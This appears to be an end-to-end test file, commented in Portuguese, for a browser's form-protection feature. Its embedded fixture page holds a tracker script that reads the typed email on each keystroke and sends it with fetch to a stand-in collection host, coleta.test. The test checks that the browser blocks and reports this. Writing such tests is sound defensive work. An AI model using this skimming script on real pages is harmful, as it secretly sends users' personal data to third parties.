import { expect, navigate, test } from './glove-app';

// FEAT-055: um "rastreador" de outro site lê o e-mail a cada tecla e tenta mandá-lo. O título
// conta o que aconteceu com o último envio.
const LEAKY_FORM = `<title>Entrar</title><body>
  <form onsubmit="return false">
    <input id="email" type="text" autocomplete="off">
    <button id="enviar" type="submit">Entrar</button>
  </form>
  <script>
    const send = (moment) => {
      const email = document.getElementById('email').value;
      const url = 'http://coleta.test:' + location.port + '/c?em=' + encodeURIComponent(email);
      fetch(url, { mode: 'no-cors' }).then(
        () => { document.title = moment + ': saiu'; },
        () => { document.title = moment + ': barrado'; },
      );
    };
    document.getElementById('email').addEventListener('input', () => send('digitando'));
    // O aviso de envio vai por IPC e o pedido pela rede: os dois disputam quem chega antes ao
    // principal. Um login de verdade só envia depois; aqui, 100 ms depois do clique.
    document.getElementById('enviar').addEventListener('click', () => {
      setTimeout(() => send('enviado'), 100);
    });
  </script>
</body>`;

test.use({ pages: { '/entrar': LEAKY_FORM } });

test('o e-mail digitado não vai a outro site antes do envio, e o painel avisa', async ({
  glove: { app, ui },
  server,
}) => {
  await navigate(ui, server.url('/entrar', 'loja.test'));
  await expect(ui.getByRole('tab', { name: 'Entrar' })).toBeVisible();
  const formPage = () => app.windows().find((candidate) => candidate.url().endsWith('/entrar'));
  await expect.poll(() => formPage() !== undefined).toBe(true);
  const page = formPage();
  if (!page) throw new Error('A página do formulário não apareceu.');

  await page.locator('#email').fill('maria@exemplo.com');
  await expect(ui.getByRole('tab', { name: 'digitando: barrado' })).toBeVisible();

  await ui.locator('.protection-button').click();
  await expect(ui.getByRole('status').filter({ hasText: 'Escudo de formulário' })).toContainText(
    'coleta.test',
  );
  await ui.keyboard.press('Escape');

  await page.locator('#enviar').click();
  await expect(ui.getByRole('tab', { name: 'enviado: saiu' })).toBeVisible();
});
